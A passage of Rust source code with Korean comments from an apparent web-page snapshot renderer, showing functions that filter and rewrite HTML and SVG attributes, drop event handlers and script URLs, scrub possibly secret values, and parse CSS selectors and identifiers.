        for (k, v) in &e.attrs {
            let kl = k.to_ascii_lowercase();
            if GLOBAL_ATTR.contains(&kl.as_str()) {
                out.push_str(&format!(" {kl}=\"{}\"", esc_attr(v)));
            } else if kl == "style" {
                if with_style {
                    let s = self.raw_style(e).unwrap_or_else(|| v.clone());
                    out.push_str(&self.style_attr(e, &s));
                }
            } else if secret && ARIA_STATE.contains(&kl.as_str()) {
                self.stats.scrubbed_values += 1;
            } else if kl.starts_with("aria-") && v.len() <= 300 && kl.bytes().all(|c| c.is_ascii_alphanumeric() || c == b'-') {
                out.push_str(&format!(" {kl}=\"{}\"", esc_attr(v)));
            } else if kl == "data-tr-sc" {
                if let Some(xy) = parse_scroll(v) {
                    self.scrolls.push(xy);
                    out.push_str(&format!(" data-tr-sc=\"{},{}\"", xy.0, xy.1));
                }
            } else if kl == "data-tr-c" {
                // 동결 때 적은 컨트롤의 순번(`js::HYBRID_CAPTURE`): 복사본에서 누른 것이 어느 컨트롤인지 복사본 기록이 요소로 가린다(`cover::copy_rec_script`). 숫자만 남긴다
                if !v.is_empty() && v.len() <= 4 && v.bytes().all(|b| b.is_ascii_digit()) {
                    out.push_str(&format!(" data-tr-c=\"{v}\""));
                }
            } else if kl == "data-tr-pa" {
                // 가상 요소의 애니메이션 표지(`js::HYBRID_CAPTURE`): 이 요소를 가리킬 새 번호를 달고 규칙을 모은다
                if let Some(k) = self.pseudo_anim(v) {
                    out.push_str(&format!(" data-tr-pa=\"{k}\""));
                }
            } else if kl == "data-tr-an" {
                out.push_str(&self.anim_mark(e, v));
            } else if kl == "data-tr-dt" {
                // 복사본 안에서 펼치고 접어도 되는 `<details>`(`js::HYBRID_CAPTURE`의 `plainDetails`: 안에 스크립트가 맡는 것이 없었다). 복사본 기록이 요약 줄 눌림을 되살리지 않는다
                if e.name == "details" && v == "1" {
                    out.push_str(" data-tr-dt=\"1\"");
                }
            } else if kl.starts_with("data-tr-") {
                // 동결 때 붙인 표지는 쓰고 나면 남기지 않는다
            } else if kl.starts_with("data-") || SELECTOR_ATTR.contains(&kl.as_str()) || self.data_names.contains_key(&kl) {
                let used = self.data_names.get(&kl).filter(|_| kl.bytes().all(|c| c.is_ascii_alphanumeric() || c == b'-' || c == b'_'));
                // `attr()`가 이 요소에서 이 값을 실제로 읽어 그린다(재료 모으기가 그려진 요소에서 가려 적었다, `data-tr-ar`). 이번 재료 모으기의 nonce가 없는 표지는 페이지가 단 것이라 믿지 않는다
                let read_here = e.attr("data-tr-ar").is_some_and(|l| ar_mark_names(l, self.src.ar_nonce, &kl));
                // 선택자가 견주는 글(선택자에 이미 적힌 글)만 쓴다: 같은 선택자가 같은 결과를 내는 값을 쓰고, 실제 값은 그 글과 같을 때만 남는다
                match used.and_then(|u| u.value_for(v, secret_attr_name(&kl), read_here)) {
                    Some(w) => {
                        if w != *v {
                            self.stats.scrubbed_values += 1;
                        }
                        out.push_str(&format!(" {kl}=\"{}\"", esc_attr(&w)));
                    }
                    None => self.drop_attr("data-*"),
                }
            }
        }
        out
    }

    /// `data-tr-pa="b:3 a:4"`(::before는 `anim[3]`, ::after는 `anim[4]`)를 멈춤 스타일의 규칙으로 옮기고 이 요소의 새 번호를 돌려준다. 옮길 것이 없으면 None.
    /// 선언 글은 블록·규칙을 열거나 닫을 수 없는 것만 받고(`{`·`}`·`@`·`<`가 없다), 주소는 다른 스타일처럼 복사본 안의 자원으로 바꾼다.
    fn pseudo_anim(&mut self, v: &str) -> Option<usize> {
        let k = self.pseudo_n;
        let mut rules = String::new();
        for tok in v.split_ascii_whitespace().take(2) {
            let Some((which, n)) = tok.split_once(':') else { continue };
            let pseudo = match which {
                "b" => "before",
                "a" => "after",
                _ => continue,
            };
            let Some(decls) = n.parse::<usize>().ok().and_then(|i| self.src.anim.get(i)).filter(|d| !d.is_empty() && !d.contains(['{', '}', '@', '<'])) else { continue };
            // 시작 시각은 자리 잡는 동안만, 스크립트 애니메이션의 지금 값은 늘
            let (timing, values) = split_timing(decls);
            if !timing.is_empty() {
                rules.push_str(&settle_rule(&format!("[data-tr-pa=\"{k}\"]::{pseudo}"), &timing));
            }
            if !values.trim().is_empty() {
                let b = self.src.base.clone();
                let rewritten = css::rewrite(values, &b, 3, &mut self.res);
                rules.push_str(&format!("[data-tr-pa=\"{k}\"]::{pseudo}{{{rewritten}}}"));
            }
        }
        if rules.is_empty() {
            return None;
        }
        self.pseudo_n += 1;
        self.pseudo_rules.push_str(&rules);
        Some(k)
    }

    /// 요소의 `style` 속성 글에 스크립트 애니메이션의 지금 값(`data-tr-an`의 시작 시각 뒤)을 덧붙인 글(다시 쓰기 전). 둘 다 없으면 None.
    fn raw_style(&self, e: &El) -> Option<String> {
        let extra = self.anim_of(e).map(|d| split_timing(d).1).filter(|s| !s.trim().is_empty());
        match (e.attr("style"), extra) {
            (Some(s), Some(x)) => Some(format!("{s};{x}")),
            (Some(s), None) => Some(s.to_string()),
            (None, Some(x)) => Some(x.to_string()),
            (None, None) => None,
        }
    }

    /// 요소의 애니메이션 표지 글(`data-tr-an=n` → `anim[n]`).
    fn anim_of(&self, e: &El) -> Option<&'a str> {
        let anim: &'a [String] = self.src.anim;
        e.attr("data-tr-an").and_then(|i| i.parse::<usize>().ok()).and_then(|i| anim.get(i)).map(String::as_str).filter(|s| !s.is_empty())
    }

    /// 요소의 애니메이션 시작 시각 선언(`data-tr-an`이 가리키는 표지 글의 맨 앞, `split_timing`). 번호가 숫자가 아니거나 블록을 열 수 있는 글이면 빈 글.
    fn anim_timing(&self, e: &El) -> String {
        let ok = e.attr("data-tr-an").is_some_and(|v| !v.is_empty() && v.len() <= 6 && v.bytes().all(|b| b.is_ascii_digit()));
        if !ok {
            return String::new();
        }
        self.anim_of(e).filter(|d| !d.contains(['{', '}', '@', '<'])).map(|d| split_timing(d).0).unwrap_or_default()
    }

    /// 요소의 애니메이션 표지(`data-tr-an="v"`): 시작 시각은 자리 잡는 동안만 걸리는 규칙으로 두고(지금 값은 `style`에 덧붙였다, `raw_style`) 표지를 남긴다.
    /// 번호는 재료 모으기가 요소마다 따로 매긴 것이다. HTML 요소와 SVG 요소(인라인 SVG의 도는 아이콘)가 같다. 시작 시각이 없으면 아무것도 남기지 않는다
    fn anim_mark(&mut self, e: &El, v: &str) -> String {
        let timing = self.anim_timing(e);
        if timing.is_empty() {
            return String::new();
        }
        self.pseudo_rules.push_str(&settle_rule(&format!("[data-tr-an=\"{v}\"]"), &timing));
        format!(" data-tr-an=\"{v}\"")
    }

    /// 요소의 `style` 속성(다시 쓴 글 `raw`)을 내보낼 속성 글. 보통은 ` style="…"` 하나다.
    /// 다만 페이지가 `style` 속성에 애니메이션을 `!important`로 적었으면(`animation: spin 1s … !important`) 그 선언이 맨 앞 계층의 시작 시각 규칙(`settle_rule`)마저 이긴다:
    /// 시작 시각을 `style`의 끝에 `!important`로 덧붙여(같은 블록에서는 뒤의 것이 이긴다) 자리 잡는 동안 걸리게 하고, 원래 글을 `data-tr-st`에 남긴다.
    /// 자리를 잡으면 복사본 기록이 `style`을 그 글로 되돌린다(`cover::copy_rec_script`의 `settle`. 검증 대상에서는 끝까지 덧붙인 채다)
    fn style_attr(&mut self, e: &El, raw: &str) -> String {
        let b = self.src.base.clone();
        let rewritten = css::rewrite(raw, &b, 3, &mut self.res);
        self.pinned_style(e, &rewritten)
    }

    /// 다 쓴 `style` 글(`css`)의 속성 글: 페이지의 `style`에 `!important` 애니메이션이 있으면 시작 시각을 덧붙이고 원래 글을 `data-tr-st`에 둔다(`style_attr`).
    fn pinned_style(&self, e: &El, css: &str) -> String {
        let page_important = e.attr("style").is_some_and(|s| {
            let l = s.to_ascii_lowercase();
            l.contains("animation") && l.contains("important")
        });
        let timing = if page_important { self.anim_timing(e) } else { String::new() };
        if timing.is_empty() {
            return format!(" style=\"{}\"", esc_attr(css));
        }
        let sep = if css.trim_end().ends_with(';') { "" } else { ";" };
        format!(" style=\"{}\" data-tr-st=\"{}\"", esc_attr(&format!("{css}{sep}{timing}")), esc_attr(css))
    }

    /// HTML 요소의 허용 속성. 주소를 담는 속성(`href`)은 요소에 맞게 따로 다루고, 나머지 주소 속성과 처리기는 만들지 않는다.
    fn attrs(&mut self, e: &El, ctx: Ctx, name: &str) -> String {
        let secret = ctx.secret_select || self.secret_el(e, name);
        let mut out = self.global_attrs(e, true, secret);
        for (k, v) in &e.attrs {
            let kl = k.to_ascii_lowercase();
            if GLOBAL_ATTR.contains(&kl.as_str()) || SELECTOR_ATTR.contains(&kl.as_str()) || kl == "style" || kl.starts_with("aria-") || kl.starts_with("data-") || self.data_names.contains_key(&kl) {
                continue;
            }
            // 입력 상태(값·체크·선택)와 글자 값을 담는 속성은 값을 읽는 규칙을 아는 기본 칸에만 남긴다(사용자 정의 요소·그 밖의 요소의 값은 비밀일 수 있다)
            if STATE_ATTR.contains(&kl.as_str()) && !state_attr_ok(e, ctx, name, &kl, v) {
                self.stats.scrubbed_values += 1;
                continue;
            }
            if kl.starts_with("on") {
                self.drop_attr(&kl);
                continue;
            }
            match kl.as_str() {
                // 그림 지도(`<img usemap="#m">` + `<map name="m"><area href>`): 문서 안 이름을 가리키는 `usemap`만 남긴다. 영역의 링크는 `a`와 같이 다룬다
                "usemap" if name == "img" && v.trim().starts_with('#') => out.push_str(&format!(" usemap=\"{}\"", esc_attr(v.trim()))),
                "href" if name == "a" || name == "area" => {
                    let t = v.trim();
                    if t.starts_with('#') {
                        out.push_str(&format!(" href=\"{}\"", esc_attr(t)));
                    } else {
                        match self.src.base.join(t) {
                            Ok(u) if matches!(u.scheme(), "http" | "https" | "mailto" | "tel") => out.push_str(&format!(" href=\"{}\"", esc_attr(u.as_str()))),
                            // 스크립트가 맡는 링크(`javascript:`)는 링크 모양(`:link`·`:any-link`의 색·밑줄·손 모양)을 지키는 빈 조각 주소로 둔다.
                            // 주소를 아예 빼면 살아 있던 페이지와 달리 보통 글처럼 그려졌다. 눌림은 복사본 기록이 되살려 그 링크에 넘긴다(가리키는 곳 없는 `#`)
                            Ok(u) if u.scheme() == "javascript" => {
                                self.drop_attr("href(javascript)");
                                out.push_str(" href=\"#\"");
                            }
                            _ => self.drop_attr("href(unsafe)"),
                        }
                    }
                }
                // `background`(표 배경 그림 등 옛 속성)은 주소라 쓰지 않는다
                "background" => self.drop_attr("background"),
                // 버튼·입력의 `type`은 보내기도 단추일 뿐이고 양식 전송은 CSP가 막는다. 그림·비디오의 주소 속성은 그 요소의 처리(`img`·`video`)가 따로 다룬다.
                "controls" => {}
                _ if ELEM_ATTR.contains(&kl.as_str()) => out.push_str(&format!(" {kl}=\"{}\"", esc_attr(v))),
                _ => self.drop_attr(&kl),
            }
        }
        if name == "a" || name == "area" {
            out.push_str(" rel=\"noopener noreferrer\"");
        }
        out
    }

    /// SVG 요소의 속성. 처리기·스크립트 주소·바깥을 가리키는 참조는 버린다. 쓸 수 없는 요소면 None.
    fn svg_attrs(&mut self, e: &El, name: &str) -> Option<String> {
        let mut out = String::new();
        if e.attr("style").is_none() {
            if let Some(s) = self.raw_style(e) {
                let b = self.src.base.clone();
                let rewritten = css::rewrite(&s, &b, 3, &mut self.res);
                out.push_str(&format!(" style=\"{}\"", esc_attr(&rewritten)));
            }
        }
        for (k, v) in &e.attrs {
            let kl = k.to_ascii_lowercase();
            if kl.starts_with("on") {
                self.drop_attr(&kl);
                continue;
            }
            if kl == "style" {
                let s = self.raw_style(e).unwrap_or_else(|| v.clone());
                out.push_str(&self.style_attr(e, &s));
                continue;
            }
            if kl == "href" || kl == "xlink:href" {
                let t = v.trim();
                if name == "use" && t.starts_with('#') {
                    out.push_str(&format!(" href=\"{}\"", esc_attr(t)));
                } else if let Some((file, frag)) = t.split_once('#').filter(|(f, id)| name == "use" && !f.is_empty() && !id.is_empty() && id.bytes().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'-' | b'_' | b'.' | b':'))) {
                    // 바깥 SVG 파일의 아이콘 모음(`sprite.svg#star`): 그 파일을 복사본 안의 자원으로 담아 같은 조각을 가리킨다(SVG 자원은 스크립트·바깥 참조가 없는 것만, `svg_safe`).
                    // 빼면 아이콘 자리가 빈 칸이 됐다
                    let b = self.src.base.clone();
                    match self.res.media(file, &b) {
                        Some(r) => out.push_str(&format!(" href=\"{r}#{frag}\"")),
                        None => self.drop_attr("href(svg)"),
                    }
                } else if name == "image" {
                    let b = self.src.base.clone();
                    match self.res.media(t, &b) {
                        Some(r) => out.push_str(&format!(" href=\"{r}\"")),
                        None => self.drop_attr("href(svg)"),
                    }
                } else {
                    self.drop_attr("href(svg)");
                }
                continue;
            }
            // SVG 요소의 `data-*`는 쓰지 않는다(안쪽 스크롤 표지도 HTML 요소에만 있다). 애니메이션 표지만 남긴다: 인라인 SVG의 도는 아이콘도 동결 때 순간에서 이어 돈다
            if kl == "data-tr-an" {
                out.push_str(&self.anim_mark(e, v));
                continue;
            }
            if kl.starts_with("data-") {
                continue;
            }
            if kl == "xmlns" || kl.starts_with("xmlns:") || kl.starts_with("xml:") {
                continue;
            }
            // 속성 값 안의 `url(...)`은 문서 안 조각 참조(`url(#a)`)만 남긴다
            if v.to_ascii_lowercase().contains("url(") && !only_fragment_urls(v) {
                self.drop_attr("url(external)");
                continue;
            }
            let lv = v.trim_start().to_ascii_lowercase();
            if lv.starts_with("javascript:") || lv.starts_with("data:") {
                self.drop_attr("script-url");
                continue;
            }
            if kl.contains(':') || !kl.bytes().all(|c| c.is_ascii_alphanumeric() || c == b'-' || c == b'_') {
                self.drop_attr(&kl);
                continue;
            }
            // 애니메이션 대상·값 속성은 요소를 이미 허용하지 않지만 이름이 남은 경우를 위해 버린다
            if matches!(kl.as_str(), "attributename" | "begin" | "end" | "dur" | "from" | "to" | "values" | "by" | "repeatcount") {
                self.drop_attr(&kl);
                continue;
            }
            out.push_str(&format!(" {k}=\"{}\"", esc_attr(v)));
        }
        if name == "svg" {
            out.push_str(" xmlns=\"http://www.w3.org/2000/svg\"");
        }
        Some(out)
    }
}

/// `id` 아래의 글(깊게, 길이 한도까지). `aria-labelledby`가 가리키는 요소의 이름을 읽는 데 쓴다.
fn deep_text(dom: &Dom, id: Id, out: &mut String, depth: usize) {
    if out.len() > 400 || depth > 40 {
        return;
    }
    match &dom.node(id).kind {
        Kind::Text(t) => out.push_str(t),
        Kind::Element(_) | Kind::Document => {
            for &c in &dom.node(id).children {
                deep_text(dom, c, out, depth + 1);
            }
        }
        _ => {}
    }
}

fn only_fragment_urls(v: &str) -> bool {
    let low = v.to_ascii_lowercase();
    low.match_indices("url(").all(|(i, _)| {
        let rest = low[i + 4..].trim_start().trim_start_matches(['"', '\'']);
        rest.starts_with('#')
    })
}

/// 안쪽 스크롤 위치 표지 `x,y`.
fn parse_scroll(v: &str) -> Option<(i64, i64)> {
    let (x, y) = v.split_once(',')?;
    let (x, y) = (x.trim().parse::<f64>().ok()?, y.trim().parse::<f64>().ok()?);
    (x.is_finite() && y.is_finite() && x.abs() < 1e7 && y.abs() < 1e7).then_some((x.round() as i64, y.round() as i64))
}

/// 스타일에 쓰이는 `data-` 속성 값으로 둘 만한가: 짧고 주소·JSON 같은 것이 아닌 글.
fn plain_data_value(v: &str) -> bool {
    v.chars().count() <= 64 && !v.contains("//") && v.chars().all(|c| c.is_alphanumeric() || matches!(c, ' ' | '-' | '_' | '.' | ',' | ':' | '#' | '%' | '+'))
}

/// 속성 선택자의 값 비교 연산자.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Op {
    /// `=`
    Eq,
    /// `~=`: 공백으로 나눈 낱말 중 하나
    Word,
    /// `|=`: 같거나 `글-`로 시작
    Dash,
    /// `^=`
    Prefix,
    /// `$=`
    Suffix,
    /// `*=`
    Contains,
}

/// 선택자 하나가 속성 값과 견주는 글(선택자에 이미 적혀 있는 글이다).
#[derive(Debug, Clone)]
struct ValueTest {
    op: Op,
    lit: String,
    /// `i` 플래그: 대소문자를 가리지 않는다.
    ci: bool,
}

impl ValueTest {
    fn matches(&self, v: &str) -> bool {
        let (a, b) = if self.ci { (v.to_ascii_lowercase(), self.lit.to_ascii_lowercase()) } else { (v.to_string(), self.lit.clone()) };
        match self.op {
            Op::Eq => a == b,
            Op::Word => !b.is_empty() && !b.contains(|c: char| c.is_ascii_whitespace()) && a.split_ascii_whitespace().any(|t| t == b),
            Op::Dash => a == b || a.starts_with(&format!("{b}-")),
            Op::Prefix => !b.is_empty() && a.starts_with(&b),
            Op::Suffix => !b.is_empty() && a.ends_with(&b),
            Op::Contains => !b.is_empty() && a.contains(&b),
        }
    }
}

/// 스타일의 선택자가 `data-` 속성을 어떻게 쓰는가.
#[derive(Debug, Clone, Default)]
struct DataUse {
    /// `[data-x]`: 있는지만 본다.
    presence: bool,
    /// `[data-x=v]`·`~=`·`|=`·`^=`·`$=`·`*=`: 값을 견준다(견주는 글과 연산자마다 하나).
    tests: Vec<ValueTest>,
    /// 스타일이 `attr(data-x)`로 값을 읽어 화면에 쓴다(`content: attr(data-content)`: 깃허브 탭 줄은 굵은 글자 폭을 이 값으로 미리 잡는다).
    /// 값이 화면의 글이나 배치가 되므로 실제 값을 남긴다(비밀 이름의 속성과 긴 값은 빼고).
    read: bool,
}

/// `attr()`로 읽히는 값으로 남길 만한가: 화면에 쓰이는 짧은 글(제어 문자 없음).
fn read_value_ok(v: &str) -> bool {
    v.chars().count() <= MAX_ATTR_READ_CHARS && !v.chars().any(char::is_control)
}

/// `attr()`로 읽히는 `data-` 값의 길이 한도(글자). 탭 이름·배지 숫자 같은 화면 글이 대상이라 넉넉하다. 이보다 긴 값은 상태 덩어리일 수 있어 남기지 않는다.
const MAX_ATTR_READ_CHARS: usize = 256;

impl DataUse {
    /// 복사본에 쓸 값. 스타일이 `attr()`로 값을 읽고(`read`) 재료 모으기가 이 요소에서 그 값이 실제로 그려진다고 적었으면(`read_here`, `data-tr-ar`) 실제 값을 그대로 남긴다
    /// (비밀 이름이 아니고 짧은 글일 때). 어느 시트가 `attr(이름)`을 쓴다는 것만으로 문서의 모든 요소에서 그 이름의 값을 남기지 않는다.
    /// 그 밖에 실제 값 `v`를 그대로 남기는 것은 `=` 선택자가 견주는 글과 같을 때뿐이다(그 글은 이미 스타일에 있다).
    /// 그 밖에는 선택자가 `v`에 내리던 판정을 그대로 내리는 값을 선택자에 적힌 글만으로 짓고(접두사·접미사·포함이면 그 글), 못 지으면 어느 선택자와도 맞지 않는 값을 쓴다. 비밀 이름의 속성은 늘 뒤쪽이다.
    /// 값 없이 있는지만 보는 선택자뿐이면 빈 값. 어느 쪽도 못 하면 None(속성을 쓰지 않는다).
    fn value_for(&self, v: &str, secret_name: bool, read_here: bool) -> Option<String> {
        if self.read && read_here && !secret_name && read_value_ok(v) {
            return Some(v.to_string());
        }
        if self.tests.is_empty() {
            return self.presence.then(String::new);
        }
        if !secret_name {
            if self.tests.iter().any(|t| t.op == Op::Eq && t.matches(v)) {
                return Some(v.to_string());
            }
            let sat: Vec<&ValueTest> = self.tests.iter().filter(|t| t.matches(v)).collect();
            if !sat.is_empty() {
                let of = |op: Op| sat.iter().filter(move |t| t.op == op).map(|t| t.lit.as_str()).collect::<Vec<_>>();
                let longest = |op: Op| of(op).into_iter().max_by_key(|l| l.len()).unwrap_or("");
                let mut cands: Vec<String> = sat.iter().map(|t| t.lit.clone()).collect();
                // 한 글로 여러 선택자를 맞춰야 할 때: 접두사 + 포함 + 접미사, 낱말들
                cands.push(format!("{}{}{}", longest(Op::Prefix), of(Op::Contains).concat(), longest(Op::Suffix)));
                cands.push(of(Op::Word).join(" "));
                if let Some(c) = cands.into_iter().find(|c| self.tests.iter().all(|t| t.matches(c) == t.matches(v))) {
                    return Some(c);
                }
            }
        }
        ["", "\u{b7}", "\u{a7}", "inert-0", "\u{2060}"].into_iter().find(|c| self.tests.iter().all(|t| !t.matches(c))).map(String::from)
    }
}

/// 글 앞머리의 CSS 식별자(영문·숫자·`-`·`_`·비 ASCII·이스케이프)를 읽어 (풀어 쓴 이름, 읽은 바이트 수)를 돌려준다.
/// 이스케이프는 `\` 뒤 16진수 1~6자리(그 뒤 공백 하나까지 읽는다)이거나 줄바꿈이 아닌 한 글자다.
fn css_ident(s: &str) -> (String, usize) {
    let mut name = String::new();
    let mut it = s.char_indices().peekable();
    let mut end = 0;
    while let Some(&(i, c)) = it.peek() {
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' || !c.is_ascii() {
            name.push(c);
            it.next();
            end = i + c.len_utf8();
        } else if c == '\\' {
            it.next();
            let Some(&(j, n)) = it.peek() else { break };
            if n == '\n' || n == '\r' || n == '\x0c' {
                break;
            }
            if n.is_ascii_hexdigit() {
                let mut code = 0u32;
                let mut digits = 0;
                let mut stop = j;
                while let Some(&(k, h)) = it.peek() {
                    match h.to_digit(16) {
                        Some(d) if digits < 6 => {
                            code = code * 16 + d;
                            digits += 1;
                            it.next();
                            stop = k + 1;
                        }
                        _ => break,
                    }
                }
                if let Some(&(k, w)) = it.peek() {
                    if matches!(w, ' ' | '\t' | '\n' | '\r' | '\x0c') {
                        it.next();
                        stop = k + w.len_utf8();
                    }
                }
                name.push(char::from_u32(code).filter(|c| *c != '\0').unwrap_or('\u{fffd}'));
                end = stop;
            } else {
                name.push(n);
                it.next();
                end = j + n.len_utf8();
            }
        } else {
            break;
        }
    }
    (name, end)
}

/// 따옴표 글(`"a\"b"`, `'x'`) 또는 따옴표 없는 식별자를 읽어 (풀어 쓴 글, 읽은 바이트 수)를 돌려준다. 닫히지 않은 따옴표 글은 None.
fn css_value(s: &str) -> Option<(String, usize)> {
    let q = s.chars().next()?;
    if q != '"' && q != '\'' {
        return Some(css_ident(s)).filter(|(n, _)| !n.is_empty());
    }
    let mut out = String::new();
    let mut it = s.char_indices().skip(1).peekable();
    while let Some((i, c)) = it.next() {
        if c == q {
            return Some((out, i + 1));
        }
        if c == '\\' {
            let Some(&(j, n)) = it.peek() else { return None };
            if n == '\n' {
                it.next();
            } else if n.is_ascii_hexdigit() {
                // `\` 뒤 16진수 1~6자리와 공백 하나
                let rest = &s[j..];
                let digits = rest.bytes().take(6).take_while(u8::is_ascii_hexdigit).count();
                let code = u32::from_str_radix(&rest[..digits], 16).unwrap_or(0xfffd);
                out.push(char::from_u32(code).filter(|c| *c != '\0').unwrap_or('\u{fffd}'));
                let skip_to = j + digits + usize::from(rest[digits..].starts_with([' ', '\t', '\n']));
                while it.peek().is_some_and(|&(k, _)| k < skip_to) {
                    it.next();
                }
            } else {
                out.push(n);
                it.next();
            }
            continue;
        }
        out.push(c);
    }
    None
}

/// CSS 글에서 `[data-이름` 선택자의 이름을 모으고, 있는지만 보는지 값을 견주는지, 견주면 어떤 연산자로 어떤 글과 견주는지 적는다.
fn collect_data_names(css: &str, out: &mut HashMap<String, DataUse>) {
    // 소문자로 바꿔도 바이트 위치는 같다(ASCII만 바꾼다): 이름과 연산자는 소문자 글에서, 견주는 글은 원문에서 읽는다(값은 대소문자를 가린다)
    let low = css.to_ascii_lowercase();
    for (i, _) in low.match_indices('[') {
        let start = low.len() - low[i + 1..].trim_start().len();
        // 이름은 CSS 식별자 규칙으로 끝까지 읽는다(`_`·비 ASCII·이스케이프 포함). `[data-account_id]`가 `data-account`를 쓰는 것으로 읽히면 안 된다
        let (name, used) = css_ident(&low[start..]);
        if selector_attr(&name) {
            // 이름 뒤 첫 글자(공백 제외)가 `]`이면 있는지만 본다. `=`나 `~|^$*`이면 값을 견준다
            let at = start + used;
            let after = low[at..].trim_start();
            let entry = out.entry(name).or_default();
            if after.starts_with(']') {
                entry.presence = true;
                continue;
            }
            let op_at = low.len() - after.len();
            let (op, op_len) = match after.as_bytes() {
                [b'=', ..] => (Op::Eq, 1),
                [b'~', b'=', ..] => (Op::Word, 2),
                [b'|', b'=', ..] => (Op::Dash, 2),
                [b'^', b'=', ..] => (Op::Prefix, 2),
                [b'$', b'=', ..] => (Op::Suffix, 2),
                [b'*', b'=', ..] => (Op::Contains, 2),
                // 알 수 없는 모양: 어떤 글과 견주는지 모른다. 견주는 선택자로 치고 아무 글에도 맞지 않는 것으로 둔다
                _ => {
                    entry.tests.push(ValueTest { op: Op::Eq, lit: "\u{0}unknown".into(), ci: false });
                    continue;
                }
            };
            let lit_at = op_at + op_len;
            let rest = css[lit_at..].trim_start();
            let lit_at = css.len() - rest.len();
            match css_value(rest) {
                Some((lit, used)) => {
                    let flag = low[lit_at + used..].trim_start();
                    let ci = flag.starts_with('i') && flag[1..].trim_start().starts_with(']');
                    entry.tests.push(ValueTest { op, lit, ci });
                }
                None => entry.tests.push(ValueTest { op: Op::Eq, lit: "\u{0}unknown".into(), ci: false }),
            }
        }
    }
    // `attr(data-x)`(`attr(data-x px, 0)` 같은 형식·대체값이 붙은 꼴 포함): 스타일이 그 값을 읽어 쓴다
    for (i, _) in low.match_indices("attr(") {
        // 다른 이름의 끝(`xattr(`)은 아니다
        if i > 0 && (low.as_bytes()[i - 1].is_ascii_alphanumeric() || matches!(low.as_bytes()[i - 1], b'-' | b'_' | b'\\')) {
            continue;
        }
        let rest = low[i + 5..].trim_start();
        let start = low.len() - rest.len();
        let (name, _) = css_ident(&low[start..]);
        if (name.starts_with("data-") && name.len() > 5) || SELECTOR_ATTR.contains(&name.as_str()) {
            out.entry(name).or_default().read = true;
        }
    }
}

/// 다시 쓴 스타일시트 글(`css::rewrite` 뒤)에서 쓸 수 있는 출처가 있는 `@font-face`의 글꼴 이름(소문자, 따옴표 없이)을 모은다.
/// 다시 쓴 글의 `url("…")`은 복사본 안의 파일이다(풀리지 않은 주소는 `none`이 됐다). `local()`도 출처로 친다.
fn font_faces(css: &str, out: &mut HashSet<String>) {
    let low = css.to_ascii_lowercase();
    for (i, _) in low.match_indices("@font-face") {
        let Some(open) = low[i..].find('{').map(|o| i + o + 1) else { continue };
        let end = low[open..].find('}').map_or(low.len(), |e| open + e);
        let (mut family, mut src) = (None, false);
        for decl in css[open..end].split(';') {
            let Some((k, v)) = decl.split_once(':') else { continue };
            match k.trim().to_ascii_lowercase().as_str() {
                "font-family" => family = Some(v.trim().trim_matches(|c| c == '"' || c == '\'').to_lowercase()),
                "src" => src = v.contains("url(\"") || v.to_ascii_lowercase().contains("local("),
                _ => {}
            }
        }
        if let Some(f) = family.filter(|_| src) {
            out.insert(f);
        }
    }
}

/// 스타일의 `:defined`가 동결 때 정의돼 있던 사용자 정의 요소(`names`)도 고르게 `:is(:defined,이름…)`으로 바꾼다(`:not(:defined)`는 그 반대가 된다).
/// 복사본에는 스크립트가 없어 사용자 정의 요소가 하나도 정의되지 않으므로, 그대로 두면 `x-menu:not(:defined){display:none}` 같은 규칙이 살아 있던 페이지와 반대로 맞는다.
/// 이름은 사용자 정의 요소 이름 꼴(영소문자로 시작하고 `-`가 든 영숫자·`-`·`_`·`.`)만 쓴다. 따옴표 안 글은 건드리지 않는다.
fn defined_rewrite(css: String, names: &[String]) -> String {
    let ok: Vec<&str> = names
        .iter()
        .map(String::as_str)
        .filter(|n| n.as_bytes().first().is_some_and(u8::is_ascii_lowercase) && n.contains('-') && n.bytes().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, b'-' | b'_' | b'.')))
        .collect();
    if ok.is_empty() || !css.to_ascii_lowercase().contains(":defined") {
        return css;
    }
    let with = format!(":is(:defined,{})", ok.join(","));
    let b = css.as_bytes();
    let mut out = String::with_capacity(css.len() + 64);
    let (mut i, mut from, mut quote) = (0, 0, 0u8);
    while i < b.len() {
        let c = b[i];
        if quote != 0 {
            if c == b'\\' {
                i += 1;
            } else if c == quote {
                quote = 0;
            }
        } else if c == b'"' || c == b'\'' {
            quote = c;
        } else if c == b':' && b.len() >= i + 8 && b[i..i + 8].eq_ignore_ascii_case(b":defined") && !b.get(i + 8).is_some_and(|n| n.is_ascii_alphanumeric() || matches!(n, b'-' | b'_')) {
            out.push_str(&css[from..i]);
            out.push_str(&with);
            i += 8;
            from = i;
            continue;
        }
        i += 1;
    }
    out.push_str(&css[from..]);
    out
}

/// 속성 문자열(` a="b" c="d"`)에서 이름이 `name`인 속성을 뺀다.
fn remove_attr(attrs: &str, name: &str) -> String {
    let needle = format!(" {name}=\"");
    let mut out = String::new();
    let mut rest = attrs;
    while let Some(p) = rest.find(&needle) {
        out.push_str(&rest[..p]);
        let after = &rest[p + needle.len()..];
        rest = after.find('"').map(|q| &after[q + 1..]).unwrap_or("");
    }
    out.push_str(rest);
    out
}

/// 프레임(iframe·frame·object·embed)의 자리인 상자에 붙이는 표지(`data-tr-if`): 복사본에서 프레임 링크는 이 상자를 눌렀을 때만 따라간다(같은 자리의 캔버스 상자는 아니다, `cover`).
fn frame_mark(name: &str) -> &'static str {
    if matches!(name, "iframe" | "frame" | "object" | "embed") { " data-tr-if" } else { "" }
}

/// 상자로 바꿀 요소의 (display, 너비, 높이). 동결 때 잰 값(`data-tr-box="display|w|h"`)이 먼저, 없으면 `width`·`height` 속성.
fn box_of(e: &El) -> (String, Option<f64>, Option<f64>) {
    if let Some(m) = e.attr("data-tr-box") {
        let mut it = m.split('|');
        let d = it.next().unwrap_or("");
        // 프레임·캔버스·비디오는 대체 요소라 `inline`이어도 크기를 가진다. 대신 들어가는 상자(`tr-box`)는 대체 요소가 아니라서 `inline`이면 크기가 사라지므로 `inline-block`으로 둔다
        let display = if matches!(d, "block" | "inline-block" | "flex" | "inline-flex" | "grid" | "inline-grid" | "none" | "table" | "list-item" | "contents") { d } else { "inline-block" };
        let w = it.next().and_then(|v| px(Some(v)));
        let h = it.next().and_then(|v| px(Some(v)));
        return (display.to_string(), w, h);
    }
    ("inline-block".to_string(), px(e.attr("width")), px(e.attr("height")))
}

